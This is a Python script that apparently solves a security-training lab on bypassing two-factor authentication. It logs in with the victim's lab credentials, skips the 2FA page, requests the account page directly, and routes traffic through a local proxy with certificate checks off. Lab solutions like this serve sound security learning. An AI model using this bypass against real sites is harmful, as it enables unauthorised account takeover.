#This lab's two-factor authentication can be bypassed. You have already obtained a valid username and password, but do not have access to the user's 2FA verification code. To solve the lab, access Carlos's account page.

#    Your credentials: wiener:peter
#    Victim's credentials carlos:montoya

import requests  # type: ignore[import-untyped]
import sys
import urllib3 

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def access_carlos_account(session, url):

    # login
    print("(+) Logging into Carlos account and bypassing 2FA...")
    login_url = url + "/login"
    login_data = {'username': 'carlos', 'password': 'montoya'}
    request = session.post(login_url, data=login_data, allow_redirects=False, verify=False, proxies=proxies)

    # condfirm bypass
    myaccount_url = url + "/my-account"
    request = session.get(myaccount_url, verify=False, proxies=proxies)
    if "Log out" in request.text:
        print("(+) 2FA Bypassed")
    else:
        print("(-) Exploit Failed")
        sys.exit(-1)

def main():
    if len(sys.argv) != 2:
        print(f"(+) Usage:{sys.argv[0]} <url>")
        print(f"(+) Example: {sys.argv[0]} www.example.com")
        sys.exit(-1)

    session =   requests.Session()
    url = sys.argv[1]
    access_carlos_account(session, url)


if __name__ == "__main__":
    main()
